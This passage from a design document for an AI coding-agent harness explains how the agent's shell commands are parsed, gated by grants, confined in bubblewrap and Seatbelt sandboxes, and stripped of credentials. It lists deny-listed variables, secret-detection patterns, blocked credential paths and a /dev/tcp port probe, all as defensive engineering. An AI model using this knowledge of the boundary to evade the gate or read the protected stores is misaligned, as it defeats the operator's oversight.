never resolved"*, the older `not_run` token, and `boundary:normaliser`), and the corpus does not record
the workspace, so intents are comparable but regions are not.

### 4i.2 What is unread now

Of 161,097 `bash` decisions (lab2x1 134,428, mac 26,180, lubuntu1 489), **9,916 are unread - 7,533 /
2,353 / 30, or 5.6% / 9.0% / 6.1%.** Nearly all of it is a value nobody wrote down:
`parameter_expansion` (3,999 commands on lab2x1, 1,831 of them unread for it alone),
`command_substitution_value` (4,985 / 2,725), `arithmetic_expansion`, `process_substitution_path`,
`compound_argument`, `expanded_heredoc` - plus `parse_error` (§4i.7). `brace_expansion` and
`ansi_c_escapes` are at **0** on every host: nothing the text decides is left in the list.

### 4i.3 What resolves, and why each is safe

- **The shell's own numbers.** `$?` was the largest single reason a command was unread, and one idiom
  - a build or a test, then `echo "exit=$?"`. The value is not in the text and never will be, but its
  reach is: a status is 0-255, `$#` is a count, `$$` and `$!` are pids, `$RANDOM` and `$LINENO` are
  small integers, and a number names no directory. The resolver writes the number `0` back
  (`intent/parameters.rs`, `NUMERIC`) and the audit row says why. Not covered: `$@`, `$*`, `$1`, `$0`,
  `$-` and every name nobody assigned - those can be paths.
- **A `for` over a list the command spells** is unrolled: the body is walked once per value with the
  variable bound, so the stages, regions, intents and shape are the ones that will run. Not unrolled:
  a glob list, an expansion list, a quoted value that splits into several words, and more than 32
  values. Certainty stays *conditional* - a loop body is still a loop body.
- **A transform of a value is not the value.** The grammar reports the same `variable_name` for
  `${X}`, `${#X}`, `${X%…}`, `${X/a/b}`, `${X:0:3}` and `${!X}`; keying on the name read all six as
  `$X`, a claim about a command nobody wrote. The check is lexical, against the operator's own text.
- **Brace expansion is the words bash makes of it**, in bash's order (leftmost outermost, rightmost
  fastest: `x{1,2}{3,4}` is `x13 x14 x23 x24`), with bash's corners - an empty alternative makes no
  word, `{{a,b}}` is `{a}` and `{b}`, `{-01..3}` pads to the sign. Bounded at 32 words, and past the
  bound the word is **unread** rather than a literal, because a literal would claim the program
  receives braces it does not. A brace beside a quoted literal is one of those words (`"x"{a,b}` is
  `xa xb`), because a quote is not an expansion and the brace stands outside it. Still unread: an
  alternative holding an expansion or whitespace, a brace INSIDE quotes, where which brace is which
  cannot be said, and `{,}` whose argument vanishes. A `for` list of braces is unrolled like any
  literal list, so `for i in {1..3}` is the three passes bash makes of it.
- **`$'…'` is decoded into the bytes the program receives**: `\n`, `\t`, `\xHH`, `\NNN`, `\uHHHH`,
  `\UHHHHHHHH`, `\cX`, each arm taken from `od -tx1` of what bash 5.2 delivered rather than from the
  manual - which is how the odd ones were got right (`\x` with no digit keeps its backslash, `\x4` is
  `0x04`, `\1011` is `A1`, `\c?` is DEL). An escape whose bytes are not a string this can carry stays
  unread.
- **`$(pwd)` is `$PWD`** - the one substitution whose value is in the text, and the idiom agents write.
  Only that spelling: `$(pwd -P)`, `$(cd x && pwd)` and `$(dirname $(pwd))` stay unread, and the inner
  command is still listed as its own stage.
- **Five shapes the census found were ours, not the grammar's.** A `$` that ends a word comes back as
  the bare token (`echo x$$`, `cargo nextest -E run=^$`) and a lone `$` is a literal dollar. A bare
  `variable_name` in an argument position (`export SKIP_SLT`). A whole command in an argument position
  (`time ( … )`, `! ( … )`) hung off the `command` node with its commands never walked, so
  `time (cargo test …)` produced no stage for `cargo` and no redirect for its log - it is walked now
  and named `compound_argument`, and the command stays unread because how a compound's value relates
  to the stage's argv is not stateable. And a brace inside quotes, where
  `gh api graphql query='{repository(…)}'` looked like an expansion: the check now runs on the text
  with every quoted character blanked. And the here-document body whose first byte is a backslash,
  which came back as an argument word of the redirect with an EMPTY body and so read as a program
  that writes nothing: the body is taken from the text instead, and an unquoted one holding a
  backquote, a `$` or a quoting backslash is unread, because the shell expands those and the bytes
  the program reads are not the bytes written.

### 4i.4 What is still unread, and why it stays that way

- **`$PATH`** is resolved now (§4j.5), and the objection that blocked it is answered rather than
  ignored: a stage under a `PATH` the command set is renamed to the file it will run, so a grant for
  `cargo` cannot settle a stage that runs another `cargo`. Where the gate cannot see the disk the
  command will run on - a remote placement, a VM, a **confined** session, a corpus replay - the `PATH`
  is left unresolved exactly as it was.
- **`$(…)`**: the command inside is read and listed; the bytes it will produce are not in the text.
- **Variables a previous command assigned** are resolved against the session's environment where one
  was observed (§4j) or against the pairs every spawn is given.
- **`parse_error`**: the grammar's own limits, by cause - §4i.7.
- **`process_substitution_path`**: the shell invents `/dev/fd/N` at runtime; the inner command is
  already read and listed.
- **`arithmetic_expansion`**, **`compound_argument`** and **`expanded_heredoc`**: arithmetic reads
  variables, and the other two are named rather than guessed.

What the parser bought a person: an unresolved action can never be covered by a grant taken over its
neighbours, so every command it learned to read makes the answers already given reach further.

### 4i.7 The parse errors, by cause

| cause | lab2x1 | mac | whose |
|---|---|---|---|
| a read-write redirect `<>` | 207 | 8 | the grammar |
| a here-document followed by another operator on its line | 122 | 4 | the grammar |
| the text is not a command this grammar reads | 96 | 22 | see below |
| a token the resolver does not name | **0** | **0** | ours - fixed |
| **total** | **425** | **34** | |

A quarter of the class was never the grammar: `partial == false` means the tree has no `ERROR` node and
no `MISSING` one, so the grammar read every byte and the resolver's own fall-through called it a parse
error - the two spellings §4i.3 fixes. The third row splits under `bash -n`: 63 of the 96 and 11 of
the 22 are text bash itself refuses (a truncated command, Lisp source inside a single-quoted argument,
a heredoc terminator that never comes), and for those the gate is right. The rest bash accepts, and
inspection found two more shapes: `%(…)` in a word, and a pair of backquotes inside an *unquoted*
here-document body, whose prose the shell would expand.

The grammar's three, each reproduced minimally, and what this tree does with each. Each is one node
away from a class of commands rather than one command - `3<>/dev/tcp` is how this operator probes
whether a port is open and `<<'SQL' 2>&1 | head` is how they run a query and look at its head:

```sh
# 1. The read-write redirect. This grammar's `file_redirect` has < > >> <& >& &> &>> and no
#    <>, so the operator recovers as an ERROR on one of the two characters.
exec 3<>/dev/tcp/127.0.0.1/5432

# 2. A here-document operator followed by ANOTHER redirect and then a pipe. `cat <<'EOF' |
#    tail` parses; `cat <<'EOF' 2>&1 | tail` does not.
cat <<'EOF' 2>&1 | tail -3
x
EOF

# 3. `%(…)` in a word: a MISSING `;` is inserted at the end of the command.
git for-each-ref --format=%(refname)
```

**Read now: the read-write redirect.** The recovery is sound when the redirect is whole - the
descriptor and the destination both land where bash puts them, the `>` ERROR between them is the
operator's second character - so `crates/code/src/shell.rs` reads the operator from the text and
credits the recovery, and `exec 3<>/dev/tcp/…` (this tree's own fleet port probe) resolves. Two
spellings are still refused, and the refusal names the operator: with no descriptor (`<>file`) the
tree holds two redirects where the shell opens one, and a destination the recovery swallowed as a
second word (`exec 3<>file cat`) is not credited either.

**Refused with the shape named: the other two.** Neither is text anybody can be talked out of, but
a refusal that says "the grammar could not read this" tells a model nothing it can act on, so each
now carries its own sentence:

- The here-document one is the grammar hanging the rest of the line off the redirect: the pipeline's
  `|` arrives inside the `2>&1`. The same redirect written before the `<<`
  (`cat 2>&1 <<'EOF' | tail`) is the same command and parses, and the refusal says so.
- `%(…)` is not a command bash runs either: `(` after an unquoted `%` is a syntax error, and the
  grammar's recovery lists the bracketed word as a command that runs. The refusal says what the
  shell says and names the quoted word (`--format='%(refname)'`), which both read.

Both are still worth filing upstream - a fix there retires the refusal rather than rewording it.
The counts in §4i.7 are the ones taken before this and are not re-measured here.

## 4j. The session's environment, as it is observed

The model's `bash` tool opens no shell process: every call is a fresh process
(`exec/host.rs::spawn`) - `/bin/sh -c <command>`, `env_clear()`ed, then given the pinned `PATH`, the
daemon's `standing_env` (`HOME`, `LETIBOT_SOCKET`, `LETIBOT_SESSION`, `SUDO_ASKPASS`,
`Config::build_env`) and the request's own pairs. What makes it one shell anyway is the trailer
(§4j.2): a call the gate observes is appended one on its way out, its report is observed into the
session's environment, and the pairs a shell reported are merged into the next call's spawn - so
an `export` in one `bash` call **is** in the next call's environment, and so is the `unset`. The
cwd does not persist: every spawn starts at the cwd the call named, because a drifting cwd sends
a relative `rm` or `git` to the wrong tree, and `cd x && ...` inside one command is still resolved
by the gate. Ruled 2026-11-04.

What the next call will really see is the pairs the harness sets plus what the last observed call
reported, minus the deny-list (§4j.5). The seed is *true by construction* (`harness::surroundings_for`):
the pinned `PATH`, `HOME` and `Config::build_env`, and the keep-list a boundary passes through
(`exec::confine::KEEP_ENV`), which is `--clearenv`'d and re-`--setenv`'d from *this* process's
environment. All of it is seeded for `Placement::Host` and for nothing else: a remote host's and a
guest's spawn export the **call's** own pairs, and the perimeter's (§4), into their own shell
(`SshBackend`'s launcher gets `export NAME=value` lines, a firecode guest its own), so a seed built
here would read a command as placed on a machine it is not on - the over-claim direction - and the
honest answer there is the unread one. The same condition arms the trailer: `Gate::observes_shell_env` is true exactly where
the seed is, so a remote or guest session runs no trailer and claims nothing. A command that
does not parse as a whole program gets no trailer either - text appended after an unterminated
heredoc or a dangling `|` would become part of the command - and the job's row keeps the model's
own text, because the append is argv and not the adjudicated command.

### 4j.2 Where it is observed: the trailer

The session's shell - the one a `!` line runs at - ends every line with an OSC trailer carrying `$?`
and `$PWD`. It carries a third field, and the separator is a **newline** rather than another `;`:

```text
ESC ] 1337 ; letibot ; <nonce> ; <status> ; <cwd> \n NAME=value;NAME=value; … BEL
```

A newline, because it is the one byte neither of the other two fields can hold: the status is a number,
a carried value is one plain word, and a `cwd` is the only field that could contain either - so the
reader splits on the first newline and parses the head exactly as before, including a `cwd` that
contains a `;`.

`shell::trailer_definition` is defined once at session start: a `for` over `compgen -e` reading each
value with bash's indirect expansion `${!n}`, a `case` glob (`''|*[!A-Za-z0-9_./:@%,-]*`) that
**drops every value that is not already one plain word**, and a length test - so the shell sends only
what the resolver could ever write back. The alternatives all need a de-quoter and a wrong de-quote is
a wrong value: `env -0` does not exist on macOS, `export -p` prints with the shell's own quoting one
dialect per shell, and `env | base64` is two forks with a newline still ambiguous.

Bounded in the shell, because the byte count is what a `$(…)` in a value can make unbounded: at most
`ENV_PAIRS` (64) names and `ENV_BYTES` (4 KiB), and a single value over `ENV_VALUE` (1 KiB) is skipped
rather than counted. The daemon applies the same three bounds and **skips** what does not fit - `cargo
test` on this box sets a 2 KiB `LD_LIBRARY_PATH`, and a report *refused* for that one name would take
the session's whole environment, `PATH` included, with it. A skipped name is not held, which is the
same answer as one nobody set. What the daemon refuses whole is a trailer it cannot believe: a pair
that is not `NAME=value`, a name that is not an identifier, a value that is not one plain word. Cost,
measured: 384 us/call against 24 us for the bare trailer and 276 us for one `$( )` fork.

Lifetime: one report replaces the last one's shell-sourced entries (what the shell says is the whole
environment it holds, so an `unset` needs no rule of its own); the harness's pairs **win over the
report for the same name**, because they are what the next `bash` call really gets; a dead shell's
entries go with it, a restart re-seeds from the same pairs, and a migrated session carries no
environment at all. A confined or remote shell reports on its own side, so the values are the
boundary's or the far box's.

### 4j.3 The one-shot call's trailer, and the deny-list

A `bash` call is not a line typed at a shell, so its trailer is not a line either:
`exec::shell::oneshot_trailer` is appended to the command the spawn runs. The parent is `/bin/sh`, so
the dump runs in a child `bash -c` that inherits exactly what the command exported; the command's
`$?` is saved before anything of ours runs and the last line exits with it, so the call's answer
stays the command's own; and a `bash` that is not on the pinned `PATH` prints nothing, so the
command's output and status are exactly what they would have been without the append. The dump body
is the one function the `!` shell's trailer uses, so the two filters cannot drift - and the one-shot
trailer declares the base that body compares against (§4j.2's two passes) from the pairs the spawn
itself applied, so its report lists what the command exported before what it started with. A secret's
value is left out of that base, because the base is text in the child's argv.

The report comes back out of the stream where the bytes arrive (`exec::jobs::Capture`), before the
secret masker, so the window, the spill file and the `produced` count never carry machinery the
command did not print and a value the shell exported is masked only where the card shows it. A
marker this build refuses to believe is stripped and **drops everything the shell said** - the last
believable report is not the current environment, and a stale value spliced into a next reading is
the lie that refuses. An empty report keeps the last one, as `ShellSession::take_env` keeps it. The
gate observes a settled call's report (`bash`, after its wait) and the wait that ends a backgrounded
run (`job_wait`); a promoted run reports when the wait that ends it does.

What a report may never carry is the deny-list (`intent::env::denied`, §4j.5's ruling). Its first
half is the BOUNDARY's own list, `boundary::env_refusal` — the one a `[boundary] env` line is
refused with, so the two cannot come to disagree — which is the loaders' namespace (`LD_*`,
`DYLD_*`), the files and options a shell reads unasked (`BASH_ENV`, `ENV`), the few that place a
command or its credential agent (`PATH`, `HOME`, `TMPDIR`, `SSH_AUTH_SOCK`), and every secret-shaped
name. The rest is the shell's machinery about itself, which no boundary has an opinion about
(`SHELLOPTS`, `BASHOPTS`, `PWD`, `OLDPWD`, `SHLVL`, `_`). A denied name is dropped, never held and
never carried: the resolver reads it as unread and the next spawn does not receive it. One list
serves both sides, so what resolves and what runs cannot disagree.

The one exception is a credential: the shell really holds it, so it is HELD — the card has to be
able to say the value came from this shell and mask it (§4j.4) — and `SessionEnv::shell_pairs` is
where it stops, by the same list. A secret reaches a command through the seat's own injection, not
because a shell exported it.

### 4j.4 What the card shows, and what it refuses to show

The resolver returns a note per substitution, and those notes are what the card and the audit row
carry:

```text
`$p` is `/home/dead/Projects/letibot` - from the environment this session's shell reported
`$CARGO_TARGET_DIR` is `/w/target` - from the pairs every command of this session is spawned with
`$GITHUB_TOKEN` is `ghp_…4c` - from the environment this session's shell reported, and it looks
  like a credential, so it is not written into this reading
```

The masking rule is a name match, not a guess at entropy: a name containing
`KEY`/`TOKEN`/`SECRET`/`PASSWORD`/`PASSWD`/`CREDENTIAL`/`PRIVATE`/`ACCESS_KEY`, or a value matching a
well-known prefix (`ghp_`, `sk-`, `AKIA`, `-----BEGIN`), is a credential; masked is the first four and
last two characters, or `…` alone for a value too short to hide anything in. `AUTH` is deliberately not
one of those words: it catches `SSH_AUTH_SOCK`, whose value is a path, so a word chosen to protect a
credential would have masked the one variable this feature is most useful for.

A credential is also not spliced into the reading. Every other value is written back into the command
text (`parameters::resolve`); a credential is left unresolved and the command stays as unread as it
was, because of where the spliced text goes: `shape_of` renders the post-substitution stages into the
approval key stored on every row and matched forever after, `Baseline.command.source` is kept, and the
oracle is shown the reading. A value in any of those is a value in the store, which is the disclosure
§3 forbids - so the fail-closed direction is also the only one that does not launder a secret into a
key.

### 4j.5 D15: which file a bare stage will run

A stage whose program is `cargo` runs whatever the current `PATH` finds, so a shape or a grant named
`cargo` is a claim about a file nobody named. D15 answers it by **naming the file**.

When: a stage runs under a `PATH` that is not the one the shell is pinned to, read from the parse in
source order - either a literal assignment in this command (`export PATH=…:$PATH` after the resolver
has written the session's `$PATH` out is a literal from that stage's byte offset on), or the session's
own `PATH` when a shell reported one that differs. A stage under the **pinned** `PATH` is not touched
at all: a grant for `cargo` is a grant about the `cargo` this box runs, and renaming it would re-key
every shape the corpus has already approved.

How: the gate resolves that name along the resolved `PATH` - each directory in order, the first
`dir/name` that is a regular file with an execute bit, which is the shell's rule - through
`Surroundings::programs`. Answered host-side, not by `command -v` in the trailer: the trailer runs
*after* a line and the names in the next line are not known when it runs, and asking the shell at
adjudication time would be a pty write and read per stage on the hot path against a shell that may be
dead, mid-command or on another machine. So `Surroundings::programs` states what the gate can honestly
see: `Host` for a session whose commands run in this daemon's own view, `None` otherwise.

Three outcomes, and the third is the safety property:

1. the file differs from the one the pinned `PATH` finds: the stage's program **becomes that file**, so
   the shape, `grant_program` and the card all name it (`/tmp/x/cargo build`), and a grant given for
   `cargo` cannot cover it, because `Grant::covers` compares the program string the reading produced.
   The intent table still reads the bare name, which is the rule a grant for `rm` covering `/bin/rm`
   depends on.
2. the file is the same: nothing changes, no churn in shapes, no re-asking.
3. the file cannot be established: **the `PATH` is not resolved at all**, exactly as before, and the
   card says which name it could not place. That is what makes *"nothing that was readable became
   unread"* true by construction - and only for a `PATH` the session supplied, which is the one case
   this feature created. A `PATH` the command's own text fixed (`export PATH=/w/bin; cat $PATH`) keeps
   the bare name it always had, because refusing there would make a *working* command unread.
   `parameters::Fixed::path` says which of the two it is.

What this does not do: it does not widen the deny-list. The shell is stateful now (§4j.3, ruled
2026-11-04) and the deny-list is what keeps the state honest - `LD_PRELOAD` is not a name carried
into every later command, and `PATH` is not a value one call picks the next call's binary with.
Both halves are one list (`intent::env::denied`): a denied name is never resolved and never
spawned, so a grant given for one command cannot settle another that runs differently because of
a variable nobody's text names - the same refusal `sets_state_for_later` makes of a durable rule
over `export*`. That list IS the boundary's (`boundary::env_refusal`, §4j.3) plus the shell's own
machinery, so a config line's refusal and a carry-over's cannot come to disagree; what is still the
operator's open ruling is whether `PATH` may be carried with the file-naming above as the honesty
mechanism, and which further names (`GIT_CONFIG_GLOBAL`, `CDPATH`, …) belong on either side. And
nothing reads an environment off disk - no `~/.bashrc`, no `environ` of a dying process,
no store column: observed means the shell said so.

### The room coordinator is outside the view

The host room coordinator (`harnessd --room`) takes its author from the connection, so a command that
could open its socket could post in the rooms as anyone. Its socket, lease and marker files
(`room-<host key>.sock`, `.lease`, `.restart` in letibot's data directory, plus
`$LETIBOT_ROOM_SOCKET` and its lease) are therefore hidden from every command boundary, and found by
scanning at each spawn so a coordinator started after the session is covered too.

- Linux: the data directory is not bound, so the files are absent. Where a wider bind reaches them (a
  tmpfs home that is a real directory, a grant of the whole home), each is covered with
  `--ro-bind /dev/null <path>` after every other bind. A command sees a character device and a
  connect fails. `ViewSpec::hiding` adds a path to the same list.
- macOS: the profile ends with `(deny network-outbound (remote unix-socket (path-literal ...)))` and a
  `file-read* file-write*` deny for each file, in both the `/var` and `/private/var` spellings. Seatbelt
  names a unix socket connect by `network-outbound`, so the file deny alone would not stop it. The rules
  come after every allow, so neither a grant nor `(allow network*)` undoes them.
- The session's daemon is outside the boundary and keeps its own connection to the coordinator.
- The daemon's own socket is not hidden. `sudo -A` reaches the daemon through it
  (`letibot-askpass` dials `$LETIBOT_SOCKET`), and the peer check in `crates/sessionlog/src/peer.rs`
  already refuses a connection from inside the daemon's tree every door except the askpass and the
  seat bookkeeping. Hiding it would need a dedicated askpass socket.
- An unconfined session has no boundary, so the peer check on the operator's chat door is its only
  guard.

## 4k. The Mac's boundary: Seatbelt

macOS has no namespaces, no cgroups and no `unshare`. What it has is **Seatbelt**: `sandbox-exec -f
<profile>`, a mandatory-access policy the kernel evaluates on every file, mach, network and process
operation the process and everything it execs performs. Deprecated, present, and what Chrome ships to
three hundred million people. `crates/tools/src/exec/seatbelt.rs`; `confine::probe` answers with a
namespace boundary on Linux and a policy boundary here, and both are the same contract: a `ViewSpec`
in, a measured `Boundary` out.

The view decides what is inside - the project read-write at its own path, the system roots read-only,
the toolchain read-only out of the *operator's* home (`.cargo`, `.rustup`, `.local/bin`, the mise
trees, `Projects/llama.cpp`, `models`, `.gitconfig`, because the session's home is fresh and holds no
toolchain), `$HOME` and `/tmp` the session's own directories, egress a decision. `confine::pieces_of`
renders it as a bubblewrap argv; `seatbelt::render_profile` renders the same view as SBPL text.
Neither reads the other, and a field added to the view breaks both or neither.

```
(deny default)
(allow process*) (allow sysctl-read) (allow signal (target self))
(allow mach-lookup (global-name "com.apple.system.logger") …)   ; six, measured
(allow file-read* (literal "/") (subpath "/usr") …)             ; system + toolchain + view
(allow file-write* (subpath <checkout>) (subpath <session home>) …)
(deny network*)                                                  ; or (allow network*)
(deny file-read* file-write* (subpath "~/.ssh") …)              ; AFTER every allow, on purpose
```

Three details in that text are measurements rather than taste:

- **`(literal "/")` is load-bearing.** A profile that allows `file-read*` on `/usr` and the rest but
  not on `/` itself makes every process abort with `SIGABRT` before `main`: something in libsystem
  reads the root directory at start-up and the sandbox's check-in dies of the refusal.
- **The deny block is emitted last**, because SBPL is last-match-wins. That is the one place this
  weaker mechanism is *stricter* than the mount namespace: a grant of the whole home directory widens
  the view, and on Linux a bind mount cannot exclude a path inside itself - here the deny rule still
  wins, so a widened view still cannot read `~/.ssh`, the keychains, the shell profiles or letibot's
  own store. The probe measures exactly that.
- **`(subpath "<TMPDIR>/xcrun_db")`** is the only thing in the per-user temp directory the profile
  reaches. `git`, `make` and `/usr/bin/python3` are `xcrun` shims that `dlopen` a cache into
  `confstr(_CS_DARWIN_USER_TEMP_DIR)`, which is *not* `TMPDIR` and so cannot be redirected into the
  session's own directory; without those two lines every one of them prints `xcrun: error: couldn't
  create cache file`.

`MACH_SERVICES` is a six-name list rather than a filter: a program wanting a service not on it fails
naming it, and the fix is one line. `Seatbelt::probe` runs one shell script **inside the profile** and
reads `probe <name> <outcome>` lines back - the same rule `Bwrap::probe` follows, guard the fact and
not the proxy:

| subject | must be | the refusal if not |
|---|---|---|
| the canary, inside a writable part of the view | unreadable | the deny list does not win -> **nothing runs** |
| a write to a path outside the checkout | `EPERM` | a write outside succeeded -> nothing runs |
| a write inside the checkout | succeeds | the boundary forbids the session's own work -> nothing runs |
| `sh -c true` | runs | fork/exec failed inside -> nothing runs |
| a nested `sh -c` reading the canary | unreadable | a child strips the boundary -> nothing runs |
| `kill -0 <this process's pid>`, from inside | `EPERM` | a signal reaches out - recorded as `Absent`, not refused |
| a connect to `127.0.0.1:1` and to `192.0.2.1:80` | `EPERM` when egress is denied | an egress decision that did not take -> nothing runs |

Nothing is sent anywhere: the loopback subject is a port nothing listens on, the external one is
TEST-NET-1 (RFC 5737, reserved for documentation and routed nowhere), and `nc -z` closes as soon as
the answer arrives.

The property table (`confine::Prop`) is how a mechanism without namespaces describes itself. Three
properties are required; the fourth is reported as `ABSENT - this OS cannot give it` and printed in
full rather than omitted:

| property | measured | how it differs from Linux |
|---|---|---|
| `file-view` | **held** - the canary is unreadable over a writable home, a write outside fails, a write inside succeeds | **denied, not absent**: `open` answers `EPERM` where a mount namespace makes the file not-there, and `absence_notes` is written for each, since a note that only knew `ENOENT` would say nothing |
| `process-isolation` | **held** - `kill -0` on a process outside is `EPERM`, `ps` is refused, and a child *inside* is still killable so job control works | no PID namespace |
| `nested` | **held** - a child `sh -c` inherits the profile and is denied the same path | the policy is applied at `exec` and inherited, so there is nothing to `unshare` out of |
| `process-absence` | **ABSENT** - macOS has no PID namespace | a process outside is unreachable, not invisible; a lookup by pid still finds it, and `/proc` does not exist |

Two seals, one `NOT APPLICABLE on this platform`: `no-new-privs` has no macOS counterpart, and what
macOS gives instead is that the kernel applies the policy at `exec`, so a setuid program inside
inherits it. No cgroup either: the lifetime half is `exec::scope::ProcessGroups`, which reaps by
process group and says in its own docs that a group can be left with `setsid` and that a group id is a
reused pid.

That counts as measured for §6, for the half the ruling is about: the consequence being guarded
against is what a program the agent wrote can **read** and **send**, because those outlive the
session. What macOS does not give is process absence, and a command that signals the daemon is a
denial of service on this box rather than a disclosure of the operator's data - so it is printed as
`ABSENT` on the boundary's own description rather than hidden.

What it costs: one profile of 87 lines, 11 rules, 61 path filters, at **+5.1 ms per exec** (100 x
`/usr/bin/true` goes 0.128 s -> 0.641 s), fixed per exec and not growing with what the command does.
The other cost is stated in the module: the toolchain is read-only, so a build that needs a new
dependency cannot fetch it into the registry from inside the boundary and fails saying so.

`HostBackend::confined` / `confined_granting` ask `confine::probe`, so on macOS a `coder` or `runner`
session gets the policy boundary and `backend_confined` is true - which is what makes `allow-all`
available on a Mac at all (`Prereq::Confinement`). The default local seat (`leticode`) with `bash` on
runs its commands in the same boundary, over the checkout, while its file tools reach from `/` and are
fenced by that same view's masks (§4m; `HostBackend::confined_over`, chosen in
`Harness::place_the_tools`); a refused probe leaves no
session at all on either platform, with `boundary_absent` and the refusal's words. Every widening re-probes through the same dispatch (`with_session_tmp`,
`grant_into_view_impl`), so what is described is what runs. `bash`, background jobs and the persistent
shell all go through `Confinement::wrap`, which for this mechanism is `sandbox-exec -f <profile>
/bin/sh -c 'export HOME=… TMPDIR=…; exec "$@"'` - the shim exists because a profile cannot set an
environment variable and `wrap` returns an argv: `HOME` is the session's own directory in the tight view and the operator's in the wide one,
`TMPDIR` the session's own, and `CARGO_HOME`/`RUSTUP_HOME` the operator's read-only toolchain in the
tight view only.

**Two levels of the default seat** (`exec::seat::Level`, decided by the session's parent):

- **Top-level session: wide.** `$HOME` is the operator's own, read-write, and the whole filesystem is
  readable. No toolchain list and no `CARGO_HOME`/`GIT_CONFIG_GLOBAL` redirection, because the real
  home makes them right. Network follows the session mode. `DENY_UNDER_HOME` (less `.config/gh`) is the
  only fence, still emitted last on a Mac and a mask on Linux, so `~/.ssh`, browser profiles, `~/.aws`,
  shell profiles and letibot's own store stay unreadable and unwritable. This restores what a session
  could do before R98 half 2 (`git push` asks and works) without opening the credential stores. The
  level is a policy both mechanisms render: `sandbox-exec` on a Mac, `bwrap --bind / /` plus masks on
  Linux, and a machine that cannot render it refuses the session rather than falling back.
- **Child (subagent): tight.** The throwaway home, the project and the toolchain read-only, the
  operator's `.gitconfig` for the commit identity (`GIT_CONFIG_GLOBAL`), `credential.helper` reset
  through `GIT_CONFIG_*`, and `.config/gh` added to the deny list (`NARROW_DENY_UNDER_HOME`). A
  worktree checkout also gets its repository's common git dir read-write
  (`seat::worktree_git_grants`), so `git commit` works. A child cannot push or land itself. Its work
  comes back through its branch and the review queue.

**GitHub credentials.** gh on macOS keeps its token in the login keychain, and the Security client
library reads `~/Library/Keychains/login.keychain-db` itself, so the deny on `Library/Keychains` makes
`gh auth token` fail inside (measured; the `SecurityServer` lookup is not enough and the file cannot
be scoped to gh's item). The deny stays. Instead the daemon, outside the boundary, runs `gh auth
token` once when a top-level seat opens and hands that seat `GH_TOKEN` plus git credential config
through the environment (`seat::github_env`: `credential.helper` reset, then a
`credential.https://github.com.helper` that answers `username=x-access-token` and
`password=$GH_TOKEN`, so only github.com gets it). If `gh` gives no token the seat opens without it
and publishes a `gh_token_absent` warning. A child never gets it. The values live in
`SeatView::secret_env` (`SecretEnv`: its `Debug` prints names only) and `HostProcesses::output` masks
them to the same length in every slice it returns. A command can still print its own `GH_TOKEN`
(masked in the result, but present in a job's output file on disk).

**Git dir protection (tight view).** A child's worktree grant is its repository's common git dir
read-write, so `git commit` works. `hooks`, `config` and each `worktrees/*/config.worktree` inside it
stay read-only (`ViewSpec::protected`, `seat::git_dir_protected`), because the operator's own git runs
those later outside the boundary. The wide view does not protect them.

Measured on a Mac (Darwin 25.6, 2026-11-03): `cargo test --offline -p letibot-tools --test seatbelt
--test seatbelt_no_helper` passes 8/8 (the toolchain runs, the checkout is written, a write outside is
refused, egress is denied, the deny list stays unreadable). Before the default seat was moved inside,
a live `writes-allowed` session asked a card for `cargo test --offline` saying "this host has no
boundary" and published no `boundary_absent`: `place_the_tools` took the confined arm only for the
`runner`, `coder` and `gatekeeper` seats. Now the `harness::open::mac_default_seat_tests` unit tests
place the default seat on this Mac and find the boundary built, no warning, a command writing the
checkout and the same command refused a write outside it. What is not measured here is the live card:
that needs a built daemon, see R98 in TODO.md for the step.

If `sandbox-exec` is missing or the probe refuses, the session is **refused**, with `boundary_absent`
and the refusal's own words, as on Linux (no `bwrap`, no delegated cgroup). Nothing falls back to the
whole host. A `leticode` session that seats no shell has no command for a boundary to go in front of,
and that one is the whole-host session `unconfined_session` is about - its file tools are held to
its perimeter (§4m), which is the only fence such a session has. Two things are deliberately left:
the profile is written per probe and never removed
(`$TMPDIR/letibot-seatbelt-<pid>/profile-<n>.sb`, outside every checkout on purpose, since a policy the
command can edit is not a policy), and `sandbox-exec` is deprecated - the day it goes, `probe` refuses
by name and every session is refused with the `boundary_absent` sentence.

## 4m. `[boundary]`: what a view holds, as config

`[boundary]` in `~/.config/letibot/leticode.toml` and the project's `leticode.toml`. Both levels are
read at every session open and unioned (a project adds to the user's). Nothing set is today's view.

```toml
[boundary]
grants_ro = ["~/datasets"]           # a child's view reads it (a top-level seat already reads all)
grants_rw = ["~/scratch"]            # writable too; the USER file only
hide = ["~/.local/bin/some-tool"]    # denied after every grant, both seats, both levels
env = { RUST_LOG = "info" }          # constants handed to every command
firecode_only = ["npm", "npx", "pnpm", "yarn", "node"]  # run only inside firecode
```

- Defaults are `GRANT_CANDIDATES` (`crates/tools/src/exec/confine.rs`): one home-relative list read
  by the Linux view, the macOS profile and a remote probe. Absent paths are skipped.
- Never granted, whatever config says: every store the seat fences (`secrets::STORES`, so `~/.ssh`
  and everything under it), the letibot store and the shell profiles, plus the home itself and `/`.
  `boundary::resolve` refuses the file with `file:line` and the key. A tight view reaches the home
  only through a grant, so a grant of an ancestor would carry the stores in.
- `env` refuses secrets and loader variables by name (`boundary::env_refusal`). Secrets travel by
  the seat's own injection (`GH_TOKEN` stays top-level only). One list: R95's carry-over reads the
  same function (§4j.3), so a name a config line may not write is not one a shell's report adds to
  every later command either, and it is refused with the same sentence.
- A config that does not parse, or breaks a rule, refuses the session. It never opens the
  unconfigured view.
- `/boundary` in a head and `letibot boundary` draw what a command gets: paths with the key that
  granted them, network, env (secrets redacted), hidden paths.

### The two seat levels, and every role, as perimeters

A **perimeter** is one session's answer to *what do my commands see*: the level (the operator's own
home and the whole filesystem, or a throwaway home with the toolchain read-only), what it adds or
hides, the env it is handed and how each of those values is computed, and which secrets it may
carry. `[perimeter.<name>]` in the user's and the project's `leticode.toml`; `crates/tools/src/exec/perimeter.rs`
composes it, `crates/harnessd/src/perimeter.rs` resolves it for a session, and a file that writes
no table is the view it always was - byte for byte (`the_default_perimeters_are_the_views_they_were`).

Two names are the levels and are built in: **`top-level`** (wide) and **`subagent`** (tight), the
two branches `seat::seat_for_level` used to hardcode. Any other name is a child's too, and is
selected at a spawn with `perimeter = "<name>"`.

```toml
[perimeter.subagent]                     # narrows EVERY child of this project
hide = ["~/datasets"]                    # denied after every grant
[perimeter.subagent.env]
RUST_LOG = "warn"                        # a constant

[perimeter.reviewer]                     # selected by `task { perimeter = "reviewer" }`
grants_ro = ["~/reviews"]                # USER file only: a project may not grant
secrets = ["github"]                     # USER file only
[perimeter.reviewer.env]
DEPLOY_TOKEN = { file = "~/.config/deploy/token" }   # read at open, OUTSIDE the box
